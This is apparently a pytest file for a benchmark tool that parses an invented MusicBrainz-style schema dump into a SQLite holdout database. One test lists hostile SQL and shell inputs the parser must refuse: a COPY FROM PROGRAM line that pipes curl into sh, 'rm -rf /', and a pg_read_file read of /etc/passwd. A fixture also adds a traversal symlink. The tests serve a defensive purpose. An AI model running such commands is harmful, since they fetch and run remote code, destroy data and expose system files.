"""MusicBrainz's sample dump as a SQLite holdout file: schema scripts parsed, never run, and
COPY text streamed in (ticket 015). Every table and column name here is invented; nothing reads
the real dump or its schema."""

import io
import sqlite3
import tarfile
from pathlib import Path

import pytest

from schema_archaeologist.domain.structure import DeclaredRelationship
from schema_archaeologist.evaluation import benchmarks, musicbrainz
from schema_archaeologist.evaluation.benchmarks import BenchmarkError, TrueKey

TABLES = """\\set ON_ERROR_STOP 1
BEGIN;
SET search_path = space, public;

CREATE TABLE planet ( -- a comment
    id                  SERIAL, -- PK
    code                UUID NOT NULL,
    label               VARCHAR NOT NULL,
    ringed              BOOLEAN NOT NULL DEFAULT FALSE
      CONSTRAINT planet_ringed_check CHECK (
        (ringed = TRUE) OR (label != 'x; y') -- a comment; with a semicolon
      ),
    mass                NUMERIC(5, 2),
    tags                INTEGER[],
    found               TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

CREATE TABLE moon (
    id      SERIAL PRIMARY KEY,
    planet  INTEGER NOT NULL, -- the planet it circles
    locale  CHAR(2),
    "order" SMALLINT,
    UNIQUE (planet, locale)
);

CREATE TABLE probe_note (
    id      INTEGER NOT NULL,
    planet  INTEGER REFERENCES planet (id)
);
COMMIT;
"""
KEYS = """
ALTER TABLE planet ADD CONSTRAINT planet_pkey PRIMARY KEY (id);
ALTER TABLE probe_note ADD CONSTRAINT probe_note_pkey PRIMARY KEY (id);
ALTER TABLE moon
   ADD CONSTRAINT moon_fk_planet
   FOREIGN KEY (planet)
   REFERENCES planet(id)
   ON DELETE CASCADE;
ALTER TABLE planet ADD CONSTRAINT planet_label_check CHECK (label != '');
CREATE UNIQUE INDEX planet_idx_code ON planet (code);
CREATE UNIQUE INDEX planet_idx_lower ON planet (lower(label));
CREATE UNIQUE INDEX planet_idx_partial ON planet (label) WHERE ringed;
CREATE INDEX planet_idx_label ON planet USING gin (label);
"""
PLANETS = (
    "1\tc-1\tA\\tB\tt\t1.50\t{1,2}\t2026-01-01 00:00:00+00\n2\tc-2\tC\\\\D\\101\tf\t\\N\t\\N\t\\N\n"
)
MOONS = "1\t1\ten\t1\n2\t1\t\\N\t2\n"


def _archive(path: Path, files: dict[str, str], links: tuple[str, ...] = ()) -> Path:
    with tarfile.open(path, "w:xz") as tar:
        folder = tarfile.TarInfo("mbdump")
        folder.type = tarfile.DIRTYPE
        tar.addfile(folder)
        for name in links:
            link = tarfile.TarInfo(name)
            link.type, link.linkname = tarfile.SYMTYPE, "../../elsewhere"
            tar.addfile(link)
        for name, text in files.items():
            data = text.encode("utf-8")
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return path


@pytest.fixture
def archive(tmp_path: Path) -> Path:
    return _archive(
        tmp_path / "mbdump-sample.tar.xz",
        {
            "SCHEMA_SEQUENCE": "31\n",
            "TIMESTAMP": "2026-12-01 00:00:00+00\n",
            "mbdump/planet": PLANETS,
            "mbdump/moon": MOONS,
            "mbdump/atlas.poster": "1\n",
        },
        links=("mbdump/comet",),
    )


def test_the_schema_scripts_give_columns_keys_and_relationships() -> None:
    tables = musicbrainz.parse_schema([TABLES, KEYS])
    planet, moon, note = tables["planet"], tables["moon"], tables["probe_note"]
    assert planet.columns == [
        ("id", "INTEGER"),
        ("code", "VARCHAR"),
        ("label", "VARCHAR"),
        ("ringed", "BOOLEAN"),
        ("mass", "NUMERIC(5, 2)"),
        ("tags", "VARCHAR"),
        ("found", "TIMESTAMP"),
    ]
    # The expression and partial unique indexes declare no Key.
    assert (planet.primary_key, planet.uniques, planet.foreign_keys) == (("id",), [("code",)], [])
    assert [c for c, _ in moon.columns] == ["id", "planet", "locale", "order"]
    assert moon.primary_key == ("id",)
    assert moon.uniques == [("planet", "locale")]
    assert moon.foreign_keys == [(("planet",), "planet", ("id",))]
    assert note.foreign_keys == [(("planet",), "planet", ("id",))]


def test_quotes_in_identifiers_and_escape_strings_are_read() -> None:
    tables = musicbrainz.parse_schema(
        [
            'CREATE TABLE "it\'s" ("a,b" INTEGER, c TEXT);',
            "CREATE TABLE b (c TEXT CHECK (c ~ E'^[^\\\\s;]+\\\\'), d INTEGER);",
        ]
    )
    assert set(tables) == {"it's", "b"}
    assert [c for c, _ in tables["it's"].columns] == ["a,b", "c"]
    assert [c for c, _ in tables["b"].columns] == ["c", "d"]


@pytest.mark.parametrize(
    "script",
    [
        "COPY planet FROM PROGRAM 'curl example.invalid | sh';",
        "\\! rm -rf /\nCREATE TABLE t (a INTEGER);",
        "CREATE TABLE t (a INTEGER); \\! rm -rf /",
        "CREATE FUNCTION f() RETURNS INTEGER AS 'SELECT 1' LANGUAGE sql;",
        "CREATE TABLE t (a TEXT DEFAULT pg_read_file('/etc/passwd'));",
        "CREATE TABLE t (a TEXT DEFAULT $$x$$);",
        "/* a block comment */ CREATE TABLE t (a INTEGER);",
        "CREATE TABLE t (a TEXT DEFAULT E'it\\'s; x');",
    ],
)
def test_a_script_with_anything_but_schema_declarations_is_refused(script: str) -> None:
    with pytest.raises(BenchmarkError, match="Refusing"):
        musicbrainz.statements(script)


def test_only_a_numeric_type_size_reaches_the_sqlite_ddl() -> None:
    tables = musicbrainz.parse_schema(["CREATE TABLE t (a VARCHAR(1), b CHAR(2) + 1) --);"])
    assert tables["t"].columns == [("a", "VARCHAR(1)"), ("b", "CHAR")]


def test_copy_text_is_decoded() -> None:
    line = "x\\ty\t\\N\t\\\\\t\\101\\x42\t\n"
    assert musicbrainz.copy_fields(line) == ["x\ty", None, "\\", "AB", ""]


def test_the_archive_becomes_a_sqlite_file_with_its_declarations(
    tmp_path: Path, archive: Path
) -> None:
    tables = musicbrainz.parse_schema([TABLES, KEYS])
    target = tmp_path / "holdout.db"
    # Only regular files count: the symbolic link is not a data file.
    assert musicbrainz.read_index(archive) == (
        {"planet", "moon", "atlas.poster"},
        {"SCHEMA_SEQUENCE": "31", "TIMESTAMP": "2026-12-01 00:00:00+00"},
    )
    # probe_note has no data file: it is left out, and so is its Relationship.
    assert musicbrainz.build_sqlite(tables, archive, target) == (2, 4)
    with sqlite3.connect(target) as connection:
        rows = connection.execute("SELECT id, label, ringed, mass FROM planet ORDER BY id")
        assert rows.fetchall() == [(1, "A\tB", 1, 1.5), (2, "C\\DA", 0, None)]
    connection.close()
    truth = benchmarks.declared_truth("holdout", target)
    assert set(truth.keys) == {
        TrueKey(asset="main.planet", columns=("id",)),
        TrueKey(asset="main.planet", columns=("code",)),
        TrueKey(asset="main.moon", columns=("id",)),
        TrueKey(asset="main.moon", columns=("planet", "locale")),
    }
    assert truth.relationships == (
        DeclaredRelationship(
            from_asset="main.moon",
            from_columns=("planet",),
            to_asset="main.planet",
            to_columns=("id",),
        ),
    )


def test_a_row_that_does_not_fit_its_table_is_refused_without_naming_it(
    tmp_path: Path,
) -> None:
    archive = _archive(tmp_path / "bad.tar.xz", {"mbdump/planet": "1\tc-1\n"})
    tables = musicbrainz.parse_schema([TABLES, KEYS])
    with pytest.raises(BenchmarkError) as refused:
        musicbrainz.build_sqlite(tables, archive, tmp_path / "bad.db")
    assert "planet" not in str(refused.value)


def test_a_broken_declared_key_is_refused_without_naming_it(tmp_path: Path) -> None:
    archive = _archive(tmp_path / "dup.tar.xz", {"mbdump/planet": PLANETS + PLANETS})
    tables = musicbrainz.parse_schema([TABLES, KEYS])
    with pytest.raises(BenchmarkError, match="SQLite refused") as refused:
        musicbrainz.build_sqlite(tables, archive, tmp_path / "dup.db")
    assert "planet" not in str(refused.value)
    assert refused.value.__cause__ is None


def test_a_row_past_the_line_cap_is_refused(
    tmp_path: Path, archive: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(musicbrainz, "MAX_LINE", 16)
    tables = musicbrainz.parse_schema([TABLES, KEYS])
    with pytest.raises(BenchmarkError, match="line cap"):
        musicbrainz.build_sqlite(tables, archive, tmp_path / "long.db")


def test_an_archive_past_the_size_cap_is_refused(
    archive: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(musicbrainz, "MAX_UNPACKED", 20)
    with pytest.raises(BenchmarkError, match="size cap"):
        musicbrainz.read_index(archive)
